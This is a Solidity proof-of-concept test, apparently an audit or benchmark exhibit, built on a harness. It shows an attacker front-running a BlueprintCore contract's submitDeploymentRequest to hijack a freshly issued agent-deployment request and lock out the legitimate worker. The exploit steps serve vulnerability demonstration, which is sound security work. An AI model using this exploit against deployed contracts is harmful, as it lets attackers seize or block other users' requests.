// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L00_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC4);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _newRequest(bytes32 pid) private returns (bytes32) {
        return blueprint.createAgentWithToken(
            pid, "test base64 proposal", address(0), "app.crestal.network", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _setup();

        bytes32 pid1 = keccak256("p1");
        bytes32 pid2 = keccak256("p2");
        bytes32 req1 = _newRequest(pid1);
        bytes32 req2 = _newRequest(pid2);

        // Legitimate worker accepts the first request before any attack.
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "legit worker submit should succeed before attack");

        // Attacker hijacks the fresh issued request.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Legitimate worker can no longer accept the fresh request.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "legit worker submit should be blocked after attack");
    }
}
